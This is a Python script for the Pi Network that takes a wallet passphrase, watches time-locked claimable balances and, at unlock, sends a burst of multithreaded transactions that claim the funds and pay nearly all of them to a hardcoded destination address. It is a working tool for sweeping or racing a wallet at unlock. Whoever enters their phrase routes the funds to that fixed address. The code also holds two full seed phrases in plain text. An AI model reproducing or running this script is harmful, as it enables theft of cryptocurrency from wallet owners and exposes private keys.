from bip_utils import Bip32Slip10Ed25519, Bip39SeedGenerator, Bip39MnemonicValidator
from stellar_sdk import Keypair, StrKey, Server, TransactionBuilder, Asset
from stellar_sdk.exceptions import BadRequestError
from datetime import datetime, timedelta, timezone
import time, threading
from concurrent.futures import ThreadPoolExecutor

# ==================== CONFIG ====================
TEN_SECONDS = 10.0
STOP_TIME = 10
REMAIN_BALANCE = 1
NETWORK_PASSPHRASE = "Pi Network"
HORIZON_URL = "https://api.mainnet.minepi.com"
BASE_FEE = 100000
your_timezone = timezone(timedelta(hours=1))

# HIGH PERFORMANCE SETTINGS
MAX_THREADS = 8   # increased for faster spam
MIN_SLEEP = 0.0001  # faster thread yielding

# --- Fee Payers ---
FEE_PAYER_MNEMONICS = [
    "keen execute throw tank rain attend shuffle celery office veteran civil face claw fashion avocado shift climb deputy patch sadness olympic picnic forward certain",
    "city vintage hungry gift west actual rib pelican recall evil shy display patrol bone whale captain desk merge talk month must trigger oyster dragon"
]

FEE_PAYERS = []
for mnemonic in FEE_PAYER_MNEMONICS:
    if not Bip39MnemonicValidator().IsValid(mnemonic):
        raise ValueError(f"Invalid fee payer mnemonic: {mnemonic}")
    seed_bytes = Bip39SeedGenerator(mnemonic).Generate()
    bip32_ctx = Bip32Slip10Ed25519.FromSeed(seed_bytes)
    derived = bip32_ctx.DerivePath("m/44'/314159'/0'")
    priv_key_bytes = derived.PrivateKey().Raw().ToBytes()
    kp = Keypair.from_secret(StrKey.encode_ed25519_secret_seed(priv_key_bytes))
    FEE_PAYERS.append(kp)

fee_index = 0
fee_lock = threading.Lock()

def get_next_fee_payer():
    global fee_index
    with fee_lock:
        kp = FEE_PAYERS[fee_index]
        fee_index = (fee_index + 1) % len(FEE_PAYERS)
        return kp

# --- Destination ---
DESTINATION_ADDRESS = "MD5HGPHVL73EBDUD2Z4K2VDRLUBC4FFN7GOBLKPK6OPPXH6TED4TQAAAAGLN4YY7AFSLE"

# --- Main Account ---
mnemonic = input("Enter Passphrase: ")
if not Bip39MnemonicValidator().IsValid(mnemonic):
    raise ValueError("Invalid mnemonic")

seed_bytes = Bip39SeedGenerator(mnemonic).Generate()
bip32_ctx = Bip32Slip10Ed25519.FromSeed(seed_bytes)
derived = bip32_ctx.DerivePath("m/44'/314159'/0'")
priv_key_bytes = derived.PrivateKey().Raw().ToBytes()
SECRET_KEY = StrKey.encode_ed25519_secret_seed(priv_key_bytes)

KP = Keypair.from_secret(SECRET_KEY)
ACCOUNT_ID = KP.public_key

# --- Server ---
server = Server(HORIZON_URL)

# --- Claimable balances ---
claimables = server.claimable_balances().for_claimant(ACCOUNT_ID).limit(200).call()
records = claimables["_embedded"]["records"]
total_claimable = sum(float(c["amount"]) for c in records)
print(f"[CLAIMABLE] Found {len(records)} claimable balances.")

UNLOCK_ID = None
UNLOCK_TIME = None
UNLOCK_BALANCE = None
UNLOCKS = False

sequence_lock = threading.Lock()

def checking_claimable_balances():
    now_utc = datetime.utcnow().replace(tzinfo=timezone.utc)
    for c in records:
        balance_id = c["id"]
        for claimant in c["claimants"]:
            if claimant["destination"] != ACCOUNT_ID:
                continue

            predicate = claimant["predicate"]
            if "not" in predicate and "abs_before" in predicate["not"]:
                unlock = datetime.fromisoformat(
                    predicate["not"]["abs_before"].replace("Z", "+00:00")
                )
                unlock_local = unlock.astimezone(your_timezone)
                diff = (unlock - now_utc).total_seconds()

                print(f"\nBalance {balance_id} | Unlock local: {unlock_local}")
                if diff <= 0:
                    print("Already unlocked.")
                else:
                    print(f"Unlocks in {diff:.2f}s")
            else:
                print(f"\nBalance {balance_id}: claimable now!")

def nextunlock():
    global UNLOCK_TIME, UNLOCK_ID, UNLOCK_BALANCE, UNLOCKS
    soonest = None
    now = datetime.utcnow().replace(tzinfo=timezone.utc)

    for c in records:
        for claimant in c["claimants"]:
            if claimant["destination"] != ACCOUNT_ID:
                continue

            predicate = claimant["predicate"]
            if "not" in predicate:
                unlock = datetime.fromisoformat(
                    predicate["not"]["abs_before"].replace("Z", "+00:00")
                )
                unlock_local = unlock.astimezone(your_timezone)

                if soonest is None or unlock_local < soonest:
                    soonest = unlock_local
                    UNLOCK_TIME = unlock_local
                    UNLOCK_ID = c["id"]
                    amt = max(float(c["amount"]) - REMAIN_BALANCE, 0)
                    UNLOCK_BALANCE = f"{amt:.6f}"
                    UNLOCKS = True

def countdown():
    while True:
        now = datetime.utcnow().replace(tzinfo=timezone.utc)
        diff = (UNLOCK_TIME - now).total_seconds()
        if diff <= 0:
            print("Unlock reached.")
            break
        if diff <= TEN_SECONDS:
            print(f"SOON! {diff:.3f}s")
            break
        print(f"[WAIT] {diff:.2f}s remaining")
        time.sleep(0.05)

def reload_account():
    return server.load_account(FEE_PAYERS[0].public_key)

ACCOUNT = reload_account()
SEQUENCE = ACCOUNT.sequence

def transaction_builder_(seq):
    acc = ACCOUNT
    acc.sequence = seq

    tx = (
        TransactionBuilder(
            source_account=acc,
            network_passphrase=NETWORK_PASSPHRASE,
            base_fee=BASE_FEE
        )
        .append_claim_claimable_balance_op(balance_id=UNLOCK_ID, source=ACCOUNT_ID)
        .append_payment_op(
            destination=DESTINATION_ADDRESS,
            amount=UNLOCK_BALANCE,
            asset=Asset.native(),
            source=ACCOUNT_ID
        )
        .add_text_memo("OK")
        .set_timeout(30)
        .build()
    )

    tx.sign(KP)
    tx.sign(get_next_fee_payer())
    return tx

def send_tx(i, seq):
    global ACCOUNT, SEQUENCE
    try:
        tx = transaction_builder_(seq)
        server.submit_transaction(tx)
        print(f"[PASS] TX {i}")

    except BadRequestError as e:
        msg = str(e)
        print(f"[SEQ ERR] {msg}")
        ACCOUNT = reload_account()
        with sequence_lock:
            SEQUENCE = ACCOUNT.sequence

    except Exception as e:
        print(f"[ERR] {i}: {e}")

def start_spamming():
    global SEQUENCE
    print("[SPAM] Ultra-fast mode active.")

    with ThreadPoolExecutor(max_workers=MAX_THREADS) as exe:
        i = 0
        while True:
            now = datetime.now(your_timezone)
            if now >= UNLOCK_TIME + timedelta(seconds=STOP_TIME):
                print("Stop window reached.")
                break

            with sequence_lock:
                seq = SEQUENCE
                SEQUENCE += 1

            exe.submit(send_tx, i, seq)
            i += 1

            time.sleep(MIN_SLEEP)

# ================= RUN =================
checking_claimable_balances()
nextunlock()

if UNLOCKS:
    print(f"\nNext unlock: {UNLOCK_TIME} | ID: {UNLOCK_ID} | Amt: {UNLOCK_BALANCE} Pi")
    countdown()

    ACCOUNT = reload_account()
    SEQUENCE = ACCOUNT.sequence
    start_spamming()
else:
    print("No unlockable balance found.")

print(f"TOTAL CLAIMABLE = {total_claimable:.6f} Pi")